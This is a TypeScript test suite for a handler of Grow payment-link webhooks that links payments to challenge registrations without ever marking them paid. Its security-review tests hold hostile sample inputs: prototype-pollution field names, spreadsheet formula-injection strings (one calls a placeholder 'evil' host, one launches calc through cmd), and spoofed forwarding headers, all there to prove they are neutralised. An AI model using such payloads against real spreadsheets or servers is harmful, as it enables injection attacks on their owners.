import { beforeEach, describe, expect, it } from "vitest";
import { resolveConfig } from "@/config/resolve";
import { clientConfigSchema } from "@/config/schema";
import { manualProvider } from "@/server/payments/manual";
import { getPaymentLinkInfoForm, growApiConfig, lookupPaymentLink } from "@/server/payments/grow-api";
import {
  GROW_LOG_HEADERS,
  growSourceIp,
  safeCell,
  growNotifyEnabled,
  growTokenMatches,
  handleGrowNotification,
  matchRegistration,
  normalizeIlPhone,
  parseGrowNotification,
} from "@/server/payments/grow-notify";
import { register } from "@/server/registration";
import { MockSheet } from "@/server/sheets/mock";
import type { RegistrationRow } from "@/server/sheets/types";
import { jlm, raw, withChanges } from "../helpers/config";

const NOW = jlm("2026-10-18T12:00");
const LINK = "4226313";
const growCfg = (pin: string | null = LINK) =>
  resolveConfig(
    withChanges(raw.manual, (c) => {
      c.registration.paid = { ...c.registration.paid!, growNotify: { enabled: true, paymentLinkProcessId: pin } };
    }),
  );
const cfg = growCfg();
const tab = cfg.challenge.sheetTabName;
const logTab = `${tab} · Grow`;
const price = cfg.registration.paid!.price;
const adapter = manualProvider("https://example.com/pay");

/** Grow payment-link callback, shaped like developers.grow.business/reference/payment-request-callback. */
function growJson(over: Record<string, string> = {}, wrap: Record<string, string> = {}) {
  return JSON.stringify({
    err: "",
    status: "1",
    ...wrap,
    data: {
      status: "שולם",
      statusCode: "2",
      transactionTypeId: "1",
      paymentType: "2",
      sum: String(price),
      paymentsNum: "0",
      allPaymentsNum: "1",
      paymentDate: " 18/10/26",
      description: " אתגר 4 ימים",
      fullName: "דנה כהן",
      payerPhone: " 0501112222",
      payerEmail: "dana@example.com",
      transactionId: "421100",
      transactionToken: "29d52adf037112121ea99be5c3ce90b9",
      paymentLinkProcessId: LINK,
      paymentLinkProcessToken: "0e515e412128b401f56c791b068b7f77e",
      asmachta: "117128222",
      cardSuffix: "4880",
      cardExp: "1127",
      processId: " 512895",
      processToken: " 3e747881212e6dd36d43e6f0072dc7049",
      ...over,
    },
  });
}

let sheet: MockSheet;
const send = (rawBody: string, contentType = "application/json", sourceIp = "3.123.194.128", c = cfg) =>
  handleGrowNotification(c, sheet, { raw: rawBody, contentType, sourceIp }, NOW);
const logRows = () => sheet.logSnapshot()[logTab]?.rows ?? [];
const col = (r: string[], h: (typeof GROW_LOG_HEADERS)[number]) => r[GROW_LOG_HEADERS.indexOf(h)];
async function reg(email: string, phone: string, fullName = "דנה כהן") {
  const r = await register(cfg, { fullName, phone, email, consents: { terms: true } }, { sheet, adapter, now: NOW, origin: "http://localhost" });
  if (!r.ok) throw new Error("setup failed");
  return r.registrationId;
}
const row = async (id: string) => (await sheet.findById(tab, id))!;

beforeEach(() => {
  sheet = new MockSheet(null);
});

describe("v1.5 Grow notify — config, token, enablement", () => {
  it("growNotify is only valid with the manual provider", () => {
    const bad = withChanges(raw.paid, (c) => {
      c.registration.paid = { ...c.registration.paid!, growNotify: { enabled: true, paymentLinkProcessId: null } };
    });
    expect(clientConfigSchema.safeParse(bad).success).toBe(false);
  });

  it("is off by default, and off during pre-registration", () => {
    const off = resolveConfig(withChanges(raw.manual, (c) => { c.registration.paid = { ...c.registration.paid!, growNotify: null }; }));
    expect(growNotifyEnabled(off)).toBe(false);
    expect(growNotifyEnabled(cfg)).toBe(true);
    const pre = resolveConfig(
      withChanges(raw.manual, (c) => {
        c.registration.paid = { ...c.registration.paid!, growNotify: { enabled: true, paymentLinkProcessId: null } };
        c.registration.preRegistration = { enabled: true, thankYouTitle: "נשמר", thankYouText: "נעדכן" };
      }),
    );
    expect(growNotifyEnabled(pre)).toBe(false);
  });

  it("token: exact match only, and a weak or missing configured token never matches", () => {
    const t = "A".repeat(20) + "b1".repeat(10);
    expect(growTokenMatches(t, t)).toBe(true);
    expect(growTokenMatches(t, t + "x")).toBe(false);
    expect(growTokenMatches(t, "")).toBe(false);
    expect(growTokenMatches(undefined, "")).toBe(false);
    expect(growTokenMatches("short", "short")).toBe(false);
    expect(growTokenMatches("a-b_c".repeat(10), "a-b_c".repeat(10))).toBe(false);
  });
});

describe("v1.5 Grow notify — parsing", () => {
  it("payment-link JSON wrapper", () => {
    const n = parseGrowNotification(growJson())!;
    expect(n).toMatchObject({ transactionId: "421100", statusCode: "2", sum: price, phone: "0501112222", processId: "512895", paymentLinkProcessId: LINK, email: "dana@example.com" });
  });

  it("form-encoded, flat (Light API style) and nested data[...]", () => {
    const flat = new URLSearchParams({ transactionId: "77", sum: "97.00", payerPhone: "0501112222", statusCode: "2" }).toString();
    expect(parseGrowNotification(flat, "application/x-www-form-urlencoded")).toMatchObject({ transactionId: "77", sum: 97 });
    const nested = new URLSearchParams({ err: "", status: "1", "data[transactionId]": "78", "data[sum]": "97", "data[statusCode]": "2" }).toString();
    expect(parseGrowNotification(nested, "application/x-www-form-urlencoded")).toMatchObject({ transactionId: "78", sum: 97, wrapperStatus: "1" });
    const asString = new URLSearchParams({ status: "1", data: JSON.stringify({ transactionId: "79", sum: "97" }) }).toString();
    expect(parseGrowNotification(asString, "application/x-www-form-urlencoded")).toMatchObject({ transactionId: "79" });
  });

  it("rejects junk and oversized bodies", () => {
    expect(parseGrowNotification("")).toBeNull();
    expect(parseGrowNotification("[1,2]", "application/json")).toBeNull();
    expect(parseGrowNotification("{not json", "application/json")).toBeNull();
    expect(parseGrowNotification("x=" + "a".repeat(70 * 1024))).toBeNull();
  });

  it("normalizes Israeli phone numbers", () => {
    expect(normalizeIlPhone("+972 50-111-2222")).toBe("0501112222");
    expect(normalizeIlPhone(" 0501112222")).toBe("0501112222");
    expect(normalizeIlPhone("123")).toBe("");
  });
});

describe("v1.5 Grow notify — never grants access", () => {
  it("a valid paid notification links ONE registration but leaves it pending (no paid, no verified time)", async () => {
    const id = await reg("dana@example.com", "0501112222");
    const r = await send(growJson());
    expect(r).toEqual({ status: 200, body: { ok: true, result: "linked" } });
    expect(await row(id)).toMatchObject({ payment_status: "pending_manual_verification", transaction_id: "grow:421100", payment_verified_at: "" });
    const [l] = logRows();
    expect(col(l!, "verdict")).toBe("linked");
    expect(col(l!, "registration_id")).toBe(id);
    expect(col(l!, "match_basis")).toBe("phone+email");
    expect(col(l!, "source_ip_published")).toBe("yes");
    // No card data in the log.
    expect(l!.join("|")).not.toMatch(/4880|1127|29d52adf|0e515e41|3e747881/);
  });

  it("no code path writes payment_status=paid, whatever the payload claims", async () => {
    const id = await reg("dana@example.com", "0501112222");
    for (const over of [{} as Record<string, string>, { status: "paid", statusCode: "2", transactionId: "1" }, { paymentStatus: "paid", transactionId: "2" }]) await send(growJson(over));
    expect((await row(id)).payment_status).toBe("pending_manual_verification");
    expect((await sheet.listAll(tab)).some((r) => r.payment_status === "paid")).toBe(false);
  });

  it("idempotent: Grow retries of the same transaction add nothing", async () => {
    const id = await reg("dana@example.com", "0501112222");
    await send(growJson());
    const again = await send(growJson());
    expect(again.body).toMatchObject({ result: "duplicate" });
    expect(logRows()).toHaveLength(1);
    expect((await row(id)).transaction_id).toBe("grow:421100");
  });
});

describe("v1.5 Grow notify — checks before linking", () => {
  it("not paid / failed wrapper → logged, nothing linked", async () => {
    const id = await reg("dana@example.com", "0501112222");
    expect((await send(growJson({ statusCode: "3", status: "נכשל" }))).body).toMatchObject({ result: "not_paid" });
    expect((await send(growJson({ transactionId: "9" }, { err: "error", status: "0" }))).body).toMatchObject({ result: "not_paid" });
    expect((await row(id)).transaction_id).toBe("");
  });

  it("wrong amount → amount_mismatch, nothing linked", async () => {
    const id = await reg("dana@example.com", "0501112222");
    expect((await send(growJson({ sum: "1" }))).body).toMatchObject({ result: "amount_mismatch" });
    expect((await send(growJson({ sum: "97abc", transactionId: "5" }))).body).toMatchObject({ result: "amount_mismatch" });
    expect((await row(id)).transaction_id).toBe("");
  });

  it("another payment link of the business → other_payment_link (when pinned)", async () => {
    const id = await reg("dana@example.com", "0501112222");
    expect((await send(growJson({ paymentLinkProcessId: "999" }))).body).toMatchObject({ result: "other_payment_link" });
    expect((await row(id)).transaction_id).toBe("");
  });

  it("not pinned yet → still links, and the log says to pin it", async () => {
    const c = growCfg(null);
    const r = await register(c, { fullName: "דנה כהן", phone: "0501112222", email: "dana@example.com", consents: { terms: true } }, { sheet, adapter, now: NOW, origin: "http://localhost" });
    expect((await send(growJson({ paymentLinkProcessId: "999" }), "application/json", "3.124.62.248", c)).body).toMatchObject({ result: "linked" });
    expect(r.ok).toBe(true);
    expect(col(logRows()[0]!, "note")).toMatch(/not pinned/);
  });

  it("from an address Grow does not publish → candidate named in the log only, registration untouched", async () => {
    const id = await reg("dana@example.com", "0501112222");
    expect((await send(growJson(), "application/json", "6.6.6.6")).body).toMatchObject({ result: "linked_unverified_source" });
    expect((await row(id)).transaction_id).toBe("");
    const [l] = logRows();
    expect(col(l!, "registration_id")).toBe(id);
    expect(col(l!, "source_ip_published")).toBe("no");
  });

  it("malformed with the right token → one log row with field names only", async () => {
    expect((await send("{\"foo\":\"bar\"}")).body).toMatchObject({ result: "malformed" });
    expect(col(logRows()[0]!, "note")).toBe("fields: foo");
  });

  it("storage failure → 503 so Grow retries", async () => {
    process.env.MOCK_SHEETS_FAIL = "1";
    try {
      expect((await send(growJson())).status).toBe(503);
    } finally {
      delete process.env.MOCK_SHEETS_FAIL;
    }
  });
});

describe("v1.5 Grow notify — matching never guesses", () => {
  const base: RegistrationRow = {
    registration_id: "r1", cohort_id: cfg.challenge.cohortId, created_at: NOW.toISOString(), full_name: "דנה כהן",
    phone: "0501112222", email: "dana@example.com", challenge_type: "paid", payment_status: "pending_manual_verification",
    payment_provider: "manual", transaction_id: "", payment_verified_at: "", consent_record: "",
  };
  const n = parseGrowNotification(growJson())!;

  it("same phone, two different people → ambiguous", () => {
    const m = matchRegistration([base, { ...base, registration_id: "r2", email: "other@example.com", full_name: "דנה כהן" }], { ...n, email: "" }, cfg.challenge.cohortId);
    expect(m.kind).toBe("ambiguous");
  });

  it("Grow email breaks a phone tie between two people", () => {
    const m = matchRegistration([base, { ...base, registration_id: "r2", email: "other@example.com" }], n, cfg.challenge.cohortId);
    expect(m).toMatchObject({ kind: "linked", basis: "phone+email" });
  });

  it("same person registered twice → newest attempt", () => {
    const m = matchRegistration([base, { ...base, registration_id: "r2" }], n, cfg.challenge.cohortId);
    expect(m).toMatchObject({ kind: "linked", row: { registration_id: "r2" } });
  });

  it("a name alone never matches; other cohorts, paid, pre-registered and pending-online rows are ignored", () => {
    const rows: RegistrationRow[] = [
      { ...base, phone: "0509999999", email: "x@example.com" },
      { ...base, registration_id: "c", cohort_id: "other" },
      { ...base, registration_id: "q", payment_status: "pre_registered" },
      { ...base, registration_id: "s", payment_status: "pending_payment", payment_provider: "mock" },
    ];
    expect(matchRegistration(rows, n, cfg.challenge.cohortId).kind).toBe("unmatched");
    // v1.6: an already approved row of the same person → possible second charge.
    expect(matchRegistration([...rows, { ...base, registration_id: "p", payment_status: "paid" }], n, cfg.challenge.cohortId).kind).toBe("already_linked");
  });

  it("the person already has a linked payment → already_linked (possible second charge), even with a free older row", () => {
    expect(matchRegistration([{ ...base, transaction_id: "grow:1" }], n, cfg.challenge.cohortId).kind).toBe("already_linked");
    expect(matchRegistration([base, { ...base, registration_id: "r2", transaction_id: "grow:1" }], n, cfg.challenge.cohortId).kind).toBe("already_linked");
  });

  it("email only when no phone matches", () => {
    expect(matchRegistration([{ ...base, phone: "0523334444" }], n, cfg.challenge.cohortId)).toMatchObject({ kind: "linked", basis: "email" });
  });
});

describe("v1.5 Grow notify — security review", () => {
  it("prototype pollution through form field names is impossible", () => {
    const body = "__proto__[polluted]=1&data[__proto__][polluted]=1&constructor[prototype][polluted]=1&data[transactionId]=5&data[sum]=97";
    const n = parseGrowNotification(body, "application/x-www-form-urlencoded");
    expect(({} as Record<string, unknown>).polluted).toBeUndefined();
    expect(n).toMatchObject({ transactionId: "5" });
    const many = Array.from({ length: 400 }, (_, i) => `f${i}=1`).join("&");
    expect(parseGrowNotification(many, "application/x-www-form-urlencoded")).toBeNull();
  });

  it("source IP: on Vercel only Vercel-set headers count; a client-sent x-forwarded-for is ignored outside dev/test", () => {
    const h = new Headers({ "x-forwarded-for": "3.123.194.128", "x-vercel-forwarded-for": "6.6.6.6", "x-real-ip": "6.6.6.6" });
    expect(growSourceIp(h, { VERCEL: "1", APP_ENV: "production" })).toBe("6.6.6.6");
    expect(growSourceIp(new Headers({ "x-forwarded-for": "3.123.194.128" }), { VERCEL: "1" })).toBe("unknown");
    expect(growSourceIp(new Headers({ "x-real-ip": "::ffff:3.123.194.128" }), { VERCEL: "1" })).toBe("3.123.194.128");
    expect(growSourceIp(new Headers({ "x-forwarded-for": "3.123.194.128" }), { APP_ENV: "production" })).toBe("unknown");
    expect(growSourceIp(new Headers({ "x-forwarded-for": "3.123.194.128" }), { APP_ENV: "preview" })).toBe("unknown");
    expect(growSourceIp(new Headers({ "x-forwarded-for": "3.123.194.128, 10.0.0.1" }), { APP_ENV: "test" })).toBe("3.123.194.128");
    expect(growSourceIp(new Headers({ "x-forwarded-for": "<script>" }), { APP_ENV: "test" })).toBe("unknown");
  });

  it("sheet cells: formulas neutralized, control characters removed, length capped; phone numbers untouched", () => {
    expect(safeCell('=HYPERLINK("http://x")')).toBe(`'=HYPERLINK("http://x")`);
    expect(safeCell("@SUM(A1)")).toBe("'@SUM(A1)");
    expect(safeCell("-2+3+cmd|' /C calc'!A0")).toMatch(/^'/);
    expect(safeCell("+972501112222")).toBe("+972501112222");
    expect(safeCell("a\u0000b\nc")).toBe("a b c");
    expect(safeCell("x".repeat(500))).toHaveLength(200);
  });

  it("injected payer fields reach the log only as inert text", async () => {
    await send(growJson({ fullName: '=IMPORTXML("http://evil","//a")', description: "+cmd|calc", payerEmail: "@x" }));
    const l = logRows()[0]!;
    expect(col(l, "full_name")).toBe(`'=IMPORTXML("http://evil","//a")`);
    expect(col(l, "description")).toBe("'+cmd|calc");
    expect(l.every((c) => !/^[=+@]/.test(c) || /^\+[\d]+$/.test(c))).toBe(true);
  });

  it("an invalid transactionId is malformed and never written to a registration", async () => {
    const id = await reg("dana@example.com", "0501112222");
    expect((await send(growJson({ transactionId: "=1+1" }))).body).toMatchObject({ result: "malformed" });
    expect((await send(growJson({ transactionId: "x".repeat(65) }))).body).toMatchObject({ result: "malformed" });
    expect((await row(id)).transaction_id).toBe("");
    expect(col(logRows()[0]!, "transaction_id")).toBe("");
  });

  it("verified/paid rows are never modified, even if the row changes between matching and writing", async () => {
    const id = await reg("dana@example.com", "0501112222");
    // Business marks the row paid by hand while the notification is being processed.
    const realList = sheet.listAll.bind(sheet);
    sheet.listAll = async (t: string) => {
      const rows = await realList(t);
      await sheet.updatePayment(tab, id, { payment_status: "paid", transaction_id: "manual-ok", payment_verified_at: NOW.toISOString() });
      return rows;
    };
    const r = await send(growJson());
    expect(r.body).toMatchObject({ result: "already_linked" });
    expect(await row(id)).toMatchObject({ payment_status: "paid", transaction_id: "manual-ok", payment_verified_at: NOW.toISOString() });
  });

  it("linking writes the transaction id only — status and verification time stay as they were", async () => {
    const id = await reg("dana@example.com", "0501112222");
    const before = await row(id);
    await send(growJson());
    const after = await row(id);
    expect({ ...after, transaction_id: "" }).toEqual({ ...before, transaction_id: "" });
    expect(after.payment_status).toBe("pending_manual_verification");
  });
});

describe("v1.5 Grow API groundwork — informational only", () => {
  it("no config without Grow-issued identifiers; never invents values", () => {
    expect(growApiConfig({})).toBeNull();
    expect(growApiConfig({ GROW_API_ENV: "sandbox" })).toBeNull();
    expect(growApiConfig({ GROW_API_ENV: "live", GROW_API_PAGE_CODE: "abc" })).toBeNull();
    expect(growApiConfig({ GROW_API_ENV: "sandbox", GROW_API_PAGE_CODE: "abc123" })).toEqual({ env: "sandbox", pageCode: "abc123", userId: null, apiKey: null });
  });

  it("getPaymentLinkInfo request uses the documented host, path and fields", async () => {
    const api = growApiConfig({ GROW_API_ENV: "sandbox", GROW_API_PAGE_CODE: "pc1" })!;
    let url = "";
    let form: FormData | null = null;
    const f = (async (u: RequestInfo | URL, init?: RequestInit) => {
      url = String(u);
      form = init!.body as FormData;
      return new Response(JSON.stringify({ status: 1, data: { transactions: [{ transactionId: "421100", statusCode: "2", sum: "97" }] } }));
    }) as typeof fetch;
    const out = await lookupPaymentLink(api, { transactionId: "421100", paymentLinkProcessId: "12128", paymentLinkProcessToken: "0e515e412128b401f56c791b068b7f77e" }, f);
    expect(url).toBe("https://sandbox.meshulam.co.il/api/light/server/1.0/getPaymentLinkInfo");
    expect(Object.fromEntries((form as unknown as FormData).entries())).toEqual({ pageCode: "pc1", paymentLinkProcessId: "12128", paymentLinkProcessToken: "0e515e412128b401f56c791b068b7f77e" });
    expect(out).toBe("sandbox http 200 status=1; tx found: statusCode=2 sum=97");
    expect(getPaymentLinkInfoForm({ ...api, apiKey: "k1" }, "1", "t").get("apiKey")).toBe("k1");
  });

  it("skips without a process token; reports failures without details", async () => {
    const api = growApiConfig({ GROW_API_ENV: "production", GROW_API_PAGE_CODE: "pc1" })!;
    expect(await lookupPaymentLink(api, { transactionId: "1", paymentLinkProcessId: "1", paymentLinkProcessToken: "" })).toMatch(/^skipped/);
    const boom = (async () => {
      throw new Error("secret detail");
    }) as typeof fetch;
    expect(await lookupPaymentLink(api, { transactionId: "1", paymentLinkProcessId: "1", paymentLinkProcessToken: "abcdefgh12" }, boom)).toBe("error: request failed");
  });

  it("an API answer that says 'paid' still never marks the registration paid", async () => {
    const id = await reg("dana@example.com", "0501112222");
    const r = await handleGrowNotification(cfg, sheet, { raw: growJson(), contentType: "application/json", sourceIp: "3.123.194.128", apiCheck: async () => "sandbox http 200 status=1; tx found: statusCode=2 sum=97" }, NOW);
    expect(r.body).toMatchObject({ result: "linked" });
    expect(col(logRows()[0]!, "api_check")).toMatch(/tx found/);
    expect(await row(id)).toMatchObject({ payment_status: "pending_manual_verification", payment_verified_at: "" });
  });

  it("no API lookup for notifications that already failed the basic checks", async () => {
    let called = 0;
    await handleGrowNotification(cfg, sheet, { raw: growJson({ sum: "1" }), contentType: "application/json", sourceIp: "3.123.194.128", apiCheck: async () => (called++, "x") }, NOW);
    expect(called).toBe(0);
  });
});
